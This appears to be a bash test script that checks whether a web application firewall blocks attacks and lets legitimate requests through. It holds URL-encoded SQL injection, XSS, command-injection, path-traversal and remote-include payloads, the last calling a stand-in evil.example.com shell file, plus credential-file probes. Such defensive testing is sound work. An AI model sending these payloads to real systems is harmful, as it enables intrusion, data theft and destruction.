#!/usr/bin/env bash
# ============================================================================
# Aerish WAF - Automated Test Suite
# ----------------------------------------------------------------------------
# Portable, CI-friendly, ZERO-dependency (bash + curl only) test harness that
# verifies the WAF is effective (attacks are BLOCKED) without breaking real
# traffic (legitimate requests PASS). Exits non-zero when the WAF leaks an
# attack, or (with --fail-on-falsepos) when it blocks legitimate traffic.
#
# It sends requests ONLY. It never mutates stack state (no config, no restarts).
#
# Usage:
#   TARGET=http://localhost:18080 tests/waf/run.sh
#   tests/waf/run.sh --target http://localhost:18080 --host api.aerish.test
#   MODE=block tests/waf/run.sh --fail-on-falsepos
#
# Env / flags:
#   TARGET            (env)  base URL of the WAF        (default http://localhost:18080)
#   HOST_HEADER       (env)  optional Host: header      (e.g. api.aerish.test)
#   MODE=block|monitor(env)  block  => attacks expected 403 (default)
#                            monitor => WAF only logs; attacks NOT expected 403
#   --target URL             same as TARGET
#   --host  HOST             same as HOST_HEADER
#   --mode  block|monitor    same as MODE
#   --fail-on-falsepos       also fail (exit non-zero) if legit traffic is blocked
#   --no-color               disable ANSI colors (also auto-off when not a TTY)
#   --timeout SECONDS        per-request curl timeout (default 10)
#   -h | --help              show help
#
# Exit codes:
#   0  all good
#   1  at least one attack LEAKED (not blocked in block mode)
#   2  no attacks leaked, but a legit request was blocked AND --fail-on-falsepos
#   3  usage / preflight error (WAF unreachable, bad args)
# ============================================================================
set -u

# ---------------------------------------------------------------------------
# Defaults & argument parsing
# ---------------------------------------------------------------------------
TARGET="${TARGET:-http://localhost:18080}"
HOST_HEADER="${HOST_HEADER:-}"
MODE="${MODE:-block}"
FAIL_ON_FALSEPOS=0
TIMEOUT="${TIMEOUT:-10}"
USE_COLOR="auto"

usage() {
  sed -n '2,45p' "$0" | sed 's/^# \{0,1\}//'
  exit "${1:-0}"
}

while [ $# -gt 0 ]; do
  case "$1" in
    --target)            TARGET="$2"; shift 2 ;;
    --target=*)          TARGET="${1#*=}"; shift ;;
    --host)              HOST_HEADER="$2"; shift 2 ;;
    --host=*)            HOST_HEADER="${1#*=}"; shift ;;
    --mode)              MODE="$2"; shift 2 ;;
    --mode=*)            MODE="${1#*=}"; shift ;;
    --fail-on-falsepos)  FAIL_ON_FALSEPOS=1; shift ;;
    --timeout)           TIMEOUT="$2"; shift 2 ;;
    --timeout=*)         TIMEOUT="${1#*=}"; shift ;;
    --no-color)          USE_COLOR="off"; shift ;;
    -h|--help)           usage 0 ;;
    *) echo "unknown argument: $1" >&2; usage 3 ;;
  esac
done

case "$MODE" in
  block|monitor) ;;
  *) echo "invalid MODE: $MODE (expected block|monitor)" >&2; exit 3 ;;
esac

# strip a trailing slash so we build clean URLs
TARGET="${TARGET%/}"

# ---------------------------------------------------------------------------
# Colors (auto-off when not a TTY or --no-color)
# ---------------------------------------------------------------------------
if [ "$USE_COLOR" = "off" ] || { [ "$USE_COLOR" = "auto" ] && [ ! -t 1 ]; }; then
  RED=""; GRN=""; YEL=""; CYN=""; BLD=""; DIM=""; RST=""
else
  RED=$'\033[31m'; GRN=$'\033[32m'; YEL=$'\033[33m'; CYN=$'\033[36m'
  BLD=$'\033[1m'; DIM=$'\033[2m'; RST=$'\033[0m'
fi

hr()  { printf '%s\n' "${CYN}------------------------------------------------------------------${RST}"; }
bar() { printf '%s\n' "${BLD}${CYN}==================================================================${RST}"; }

# ---------------------------------------------------------------------------
# Shared curl invocation
#   http_get <path> [extra curl args...]   -> echoes the HTTP status code
#   http_raw <extra curl args...>          -> echoes the HTTP status code
# Common flags: silent, discard body, follow-no-redirect, host header (opt).
# ---------------------------------------------------------------------------
COMMON_CURL=(-s -o /dev/null -w '%{http_code}' --max-time "$TIMEOUT")
[ -n "$HOST_HEADER" ] && COMMON_CURL+=(-H "Host: ${HOST_HEADER}")
# Over https the WAF needs the name in the handshake already, a header comes too late. -k: a test
# site may have a certificate of its own.
SENT_TO="$TARGET"
case "$HOST_HEADER $TARGET" in " "*) ;; *" https://"*)
  at="${TARGET#https://}"; at="${at%%/*}"; case "$at" in *"]") at="$at:443" ;; *:*) ;; *) at="$at:443" ;; esac
  COMMON_CURL+=(-k --connect-to "::$at"); TARGET="https://$HOST_HEADER" ;;
esac

http_raw() {
  curl "${COMMON_CURL[@]}" "$@" 2>/dev/null
}
http_get() {
  local path="$1"; shift
  curl "${COMMON_CURL[@]}" "$@" "${TARGET}${path}" 2>/dev/null
}

# ---------------------------------------------------------------------------
# Preflight: is the WAF reachable at all? Avoids a wall of confusing "000".
# ---------------------------------------------------------------------------
bar
printf '%s\n' "${BLD}${CYN}  Aerish WAF - automated test suite${RST}"
bar
printf '  %-14s %s\n' "Target:"  "$SENT_TO"
printf '  %-14s %s\n' "Host hdr:" "${HOST_HEADER:-<none>}"
printf '  %-14s %s\n' "Mode:"    "$MODE"
printf '  %-14s %s\n' "Fail-FP:" "$([ "$FAIL_ON_FALSEPOS" -eq 1 ] && echo yes || echo no)"
echo ""

preflight="$(http_get / )"
if [ "$preflight" = "000" ]; then
  echo "${RED}  ✕ Cannot reach the WAF at ${SENT_TO}${RST}"
  echo "    Is the stack up? (deployment/local: docker compose up -d; wait for healthy)"
  echo "    Override the target with:  TARGET=http://host:port tests/waf/run.sh"
  exit 3
fi
echo "${DIM}  preflight GET / -> HTTP ${preflight}${RST}"
echo ""

# ---------------------------------------------------------------------------
# Counters
# ---------------------------------------------------------------------------
att_total=0; att_blocked=0; att_leaked=0
leg_total=0; leg_passed=0; leg_blocked=0
# Collected false positives (legit blocked) for the summary.
FP_LIST=""

# ---------------------------------------------------------------------------
# Result helpers
#
# attack <label> <curl-args...>
#   In block mode:   PASS if 403 (blocked). FAIL (leak) otherwise.
#   In monitor mode: recorded but never fails the suite (WAF only logs).
#
# legit <label> <curl-args...>
#   PASS if NOT 403 (i.e. reached origin: 200/301/404-origin/etc).
#   FAIL (false positive) if 403 (WAF blocked legitimate traffic).
#   A 404 from the origin (whoami echoes, so rarely happens here) is still a
#   PASS - it means the WAF let it through; only the origin didn't have it.
# ---------------------------------------------------------------------------
# attack <label> <curl-args...>
#   Standard attack: blocked iff HTTP 403.
attack() {
  local label="$1"; shift
  local code; code="$(http_raw "$@")"
  att_total=$((att_total + 1))
  # Is this status a valid "blocked" outcome for this test?
  local is_block=0
  if [ "$code" = "403" ]; then
    is_block=1
  fi
  if [ "$MODE" = "monitor" ]; then
    # Monitor mode: WAF logs but does not enforce. We only report, never fail.
    if [ "$is_block" = "1" ]; then
      att_blocked=$((att_blocked + 1))
      printf "  ${YEL}%-9s${RST} %-34s -> ${YEL}%s${RST} ${DIM}(monitor: blocked)${RST}\n" "MONITOR" "$label" "$code"
    else
      printf "  ${YEL}%-9s${RST} %-34s -> ${YEL}%s${RST} ${DIM}(monitor: logged)${RST}\n" "MONITOR" "$label" "$code"
    fi
    return
  fi
  if [ "$is_block" = "1" ]; then
    att_blocked=$((att_blocked + 1))
    printf "  ${GRN}%-9s${RST} %-34s -> ${GRN}%s${RST}\n" "BLOCKED" "$label" "$code"
  else
    att_leaked=$((att_leaked + 1))
    printf "  ${RED}%-9s${RST} %-34s -> ${RED}%s${RST}  ${YEL}(LEAK: expected 403)${RST}\n" "LEAK" "$label" "$code"
  fi
}

legit() {
  local label="$1"; shift
  local code; code="$(http_raw "$@")"
  leg_total=$((leg_total + 1))
  if [ "$code" = "403" ]; then
    leg_blocked=$((leg_blocked + 1))
    FP_LIST="${FP_LIST}    - ${label} (HTTP 403)"$'\n'
    printf "  ${RED}%-9s${RST} %-34s -> ${RED}%s${RST}  ${YEL}(FALSE POSITIVE)${RST}\n" "BLOCKED" "$label" "$code"
  elif [ "$code" = "000" ]; then
    # Transport error - count as blocked-ish so it is visible, but it is a
    # connectivity problem rather than a WAF decision.
    leg_blocked=$((leg_blocked + 1))
    FP_LIST="${FP_LIST}    - ${label} (transport error 000)"$'\n'
    printf "  ${RED}%-9s${RST} %-34s -> ${RED}%s${RST}  ${YEL}(no response)${RST}\n" "ERROR" "$label" "$code"
  else
    leg_passed=$((leg_passed + 1))
    # Distinguish a clean origin 200 from a non-403 that is still "let through"
    # (e.g. 301/404-origin). Both are PASS: the WAF did not block.
    local note=""
    case "$code" in
      200) note="" ;;
      404) note=" ${DIM}(origin 404, not WAF)${RST}" ;;
      *)   note=" ${DIM}(passed WAF, origin ${code})${RST}" ;;
    esac
    printf "  ${GRN}%-9s${RST} %-34s -> ${GRN}%s${RST}%b\n" "PASS" "$label" "$code" "$note"
  fi
}

# ===========================================================================
# PART A - ATTACK PAYLOADS  (expect 403 / BLOCKED in block mode)
# 25+ payloads across OWASP categories, multiple variants per category.
# All values are URL-encoded so curl sends them verbatim.
# ===========================================================================
echo "${BLD}A) Attack payloads${RST} ${DIM}(inspected & blocked at the WAF; expect 403)${RST}"
hr

# ---- SQL injection (4 variants) -------------------------------------------
attack "SQLi: ' OR 1=1"            "${TARGET}/login?user=admin%27%20OR%201%3D1--%20-"
attack "SQLi: UNION SELECT"        "${TARGET}/products?id=1%20UNION%20SELECT%20username%2Cpassword%20FROM%20users"
attack "SQLi: boolean AND sleep"   "${TARGET}/item?id=1%20AND%20SLEEP%285%29"
attack "SQLi: comment/stack"       "${TARGET}/q?id=1%3B%20DROP%20TABLE%20users%3B--%20"

# ---- Cross-site scripting (5 variants) ------------------------------------
attack "XSS: <script>alert"        "${TARGET}/search?q=%3Cscript%3Ealert%28document.cookie%29%3C%2Fscript%3E"
attack "XSS: <img onerror>"        "${TARGET}/c?x=%3Cimg%20src%3Dx%20onerror%3Dalert%281%29%3E"
attack "XSS: <svg onload>"         "${TARGET}/c?x=%3Csvg%2Fonload%3Dalert%281%29%3E"
attack "XSS: event handler"        "${TARGET}/c?x=%22%3E%3Cbody%20onload%3Dalert%281%29%3E"
attack "XSS: javascript: URI"      "${TARGET}/redir?u=javascript%3Aalert%28document.domain%29"

# ---- RCE / command injection (4 variants) ---------------------------------
# Note: a *bare* `;id` (no path/args) is NOT reliably blocked by OWASP CRS at
# paranoia 2 - it needs a recognizable command token. We use realistic variants
# that CRS blocks (see README "Known non-blocked" for the bare-`;id` caveat).
attack "RCE: ;cat /etc/passwd"     "${TARGET}/ping?host=127.0.0.1%3Bcat%20%2Fetc%2Fpasswd"
attack "RCE: \$(cat passwd)"       "${TARGET}/run?cmd=%24%28cat%20%2Fetc%2Fpasswd%29"
attack "RCE: backtick"             "${TARGET}/run?cmd=%60id%60"
attack "RCE: pipe to sh"           "${TARGET}/run?cmd=cat%20%2Fetc%2Fpasswd%20%7C%20sh"

# ---- LFI / RFI (3 variants) -----------------------------------------------
attack "LFI: ../../etc/passwd"     "${TARGET}/download?file=..%2F..%2F..%2F..%2Fetc%2Fpasswd"
attack "LFI: php:// wrapper"       "${TARGET}/view?p=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex.php"
attack "RFI: remote include"       "${TARGET}/load?page=http%3A%2F%2Fevil.example.com%2Fshell.txt"

# ---- Path traversal - encoded (2 variants) --------------------------------
attack "Traversal: %2e%2e encoded" "${TARGET}/static?f=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
attack "Traversal: double-encoded" "${TARGET}/static?f=%252e%252e%252f%252e%252e%252fetc%252fpasswd"

# ---- Protocol anomalies (3 variants) --------------------------------------
# Bad/rare method against origin path (CRS blocks non-allowlisted methods).
attack "Proto: bad method (TRACK)" -X TRACK "${TARGET}/"
# HTTP response-splitting / CRLF injection carried in a request parameter
# (curl cannot inject a raw CRLF into a header value, so we test the param path,
# which is what CRS's CRLF rules actually inspect).
attack "Proto: CRLF injection"     "${TARGET}/redir?url=http%3A%2F%2Fevil%0d%0aSet-Cookie%3A%20x%3D1"
# Contradicting lengths (request smuggling) are not counted here. A proxy may refuse them
# (400, 403) or send the request on with ONE length (2xx); both are safe. Whether both lengths
# reached the application can only be seen there: tests/engine/run.sh looks.
printf "  ${DIM}%-9s %-34s -> %s (not counted: 400, 403 and one length passed on are all safe; tests/engine/run.sh checks it)${RST}\n" \
  "INFO" "Proto: TE+CL smuggling" "$(http_raw -H "Transfer-Encoding: chunked" -H "Content-Length: 4" -X POST --data "0" "${TARGET}/" || true)"

# ---- Scanner / bad-reputation User-Agents (3 variants) --------------------
attack "Scanner UA: sqlmap"        -A "sqlmap/1.7-dev" "${TARGET}/"
attack "Scanner UA: nikto"         -A "Mozilla/5.00 (Nikto/2.1.6)" "${TARGET}/"
attack "Scanner UA: nmap NSE"      -A "Mozilla/5.0 (compatible; Nmap Scripting Engine)" "${TARGET}/"

# ---- Sensitive path / secret-file probes (3 variants) ---------------------
# CRS's restricted-file/backdoor rules block secret-file probes by extension or
# well-known name. NOTE: app-login paths like /wp-login.php are NOT blocked by
# path alone at PL2 (they are legitimate app routes for some sites) - see README.
attack "Sensitive: /.env"          "${TARGET}/.env"
attack "Sensitive: /.git/config"   "${TARGET}/.git/config"
attack "Sensitive: /.aws/creds"    "${TARGET}/.aws/credentials"

echo ""

# ===========================================================================
# PART B - LEGITIMATE TRAFFIC  (expect NOT 403 / PASS)
# 15+ requests that are reasonable yet prone to false positives.
# "Passed" == NOT blocked by the WAF (any non-403 response).
# ===========================================================================
echo "${BLD}B) Legitimate traffic${RST} ${DIM}(should reach origin; PASS = not 403)${RST}"
hr

# ---- normal navigation / API paths ----------------------------------------
legit "Homepage /"                 "${TARGET}/"
legit "Health /api/health"         "${TARGET}/api/health"
legit "Product /products/42"       "${TARGET}/products/42"
legit "Search q=hello world"       "${TARGET}/search?q=hello%20world"

# ---- content that MENTIONS SQL/keywords but is benign ---------------------
legit "Article mentions SELECT"    -H "Content-Type: application/json" \
                                   --data '{"content":"SELECT explained for beginners"}' \
                                   "${TARGET}/api/articles"
legit "Article mentions DROP/JOIN" -H "Content-Type: application/json" \
                                   --data '{"title":"How to DROP a bad habit and JOIN a gym"}' \
                                   "${TARGET}/api/articles"

# ---- normal JSON API bodies -----------------------------------------------
legit "JSON login body"            -H "Content-Type: application/json" \
                                   --data '{"user":"alice","pass":"s3cret-P@ss"}' \
                                   "${TARGET}/api/login"
legit "JSON nested order"          -H "Content-Type: application/json" \
                                   --data '{"order":{"items":[{"sku":"AB-12","qty":3}],"note":"leave at door"}}' \
                                   "${TARGET}/api/orders"

# ---- long query, base64, unicode ------------------------------------------
legit "Long query string"          "${TARGET}/report?ids=$(printf '%s' {1..60} | tr ' ' ',' )"
legit "Base64 token param"         "${TARGET}/verify?t=U2VsZWN0aW9uIG9mIHRoZSBmaW5lc3QgZ29vZHMgYXZhaWxhYmxl"
legit "Unicode search (café/日本)"  "${TARGET}/search?q=caf%C3%A9%20%E6%97%A5%E6%9C%AC%E8%AA%9E"

# ---- reasonable cookies / headers -----------------------------------------
legit "Session cookie + UA"        -H "Cookie: session=abc123; theme=dark; lang=en-US" \
                                   -A "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36" \
                                   "${TARGET}/dashboard"
legit "Referer + Accept headers"   -H "Referer: https://www.google.com/search?q=aerish" \
                                   -H "Accept: text/html,application/xhtml+xml" \
                                   "${TARGET}/"

# ---- small upload / form post ---------------------------------------------
legit "Small form POST"            -H "Content-Type: application/x-www-form-urlencoded" \
                                   --data "name=Jane+Doe&email=jane%40example.com&msg=Hello+there" \
                                   "${TARGET}/contact"
legit "Small file upload"          -F "file=@-;filename=note.txt;type=text/plain" \
                                   "${TARGET}/upload" <<< "just a small harmless note"

# ---- a couple more benign-but-spicy edges ---------------------------------
legit "URL with math ( a=1&b=2 )"  "${TARGET}/calc?a=1&b=2&op=add"
legit "Path with dot in name"      "${TARGET}/files/report.2026.final.pdf"

echo ""

# ===========================================================================
# SUMMARY & EXIT CODE
# ===========================================================================
bar
printf '%s\n' "${BLD}Summary${RST}"
hr

if [ "$MODE" = "block" ]; then
  printf "  Attacks blocked : ${GRN}%d${RST}/%d" "$att_blocked" "$att_total"
  if [ "$att_leaked" -gt 0 ]; then
    printf "    ${RED}LEAKED: %d${RST}\n" "$att_leaked"
  else
    printf "    ${GRN}(none leaked)${RST}\n"
  fi
else
  printf "  Attacks (monitor): ${YEL}%d flagged${RST}/%d ${DIM}(not enforced)${RST}\n" "$att_blocked" "$att_total"
fi

printf "  Legit passed    : ${GRN}%d${RST}/%d" "$leg_passed" "$leg_total"
if [ "$leg_blocked" -gt 0 ]; then
  printf "    ${RED}FALSE POSITIVES: %d${RST}\n" "$leg_blocked"
else
  printf "    ${GRN}(no false positives)${RST}\n"
fi

if [ -n "$FP_LIST" ]; then
  echo ""
  echo "  ${YEL}Legitimate requests blocked by the WAF (false positives):${RST}"
  printf '%s' "$FP_LIST"
fi
echo ""

# --- decide exit code -------------------------------------------------------
rc=0
if [ "$MODE" = "block" ] && [ "$att_leaked" -gt 0 ]; then
  echo "${RED}${BLD}RESULT: FAIL - ${att_leaked} attack(s) leaked past the WAF.${RST}"
  rc=1
elif [ "$FAIL_ON_FALSEPOS" -eq 1 ] && [ "$leg_blocked" -gt 0 ]; then
  echo "${YEL}${BLD}RESULT: FAIL - ${leg_blocked} legitimate request(s) blocked (--fail-on-falsepos).${RST}"
  rc=2
else
  if [ "$leg_blocked" -gt 0 ]; then
    echo "${GRN}${BLD}RESULT: PASS${RST} ${YEL}(note: ${leg_blocked} false positive(s); not failing without --fail-on-falsepos)${RST}"
  else
    echo "${GRN}${BLD}RESULT: PASS - attacks blocked, legit traffic clean.${RST}"
  fi
  rc=0
fi
bar
exit "$rc"
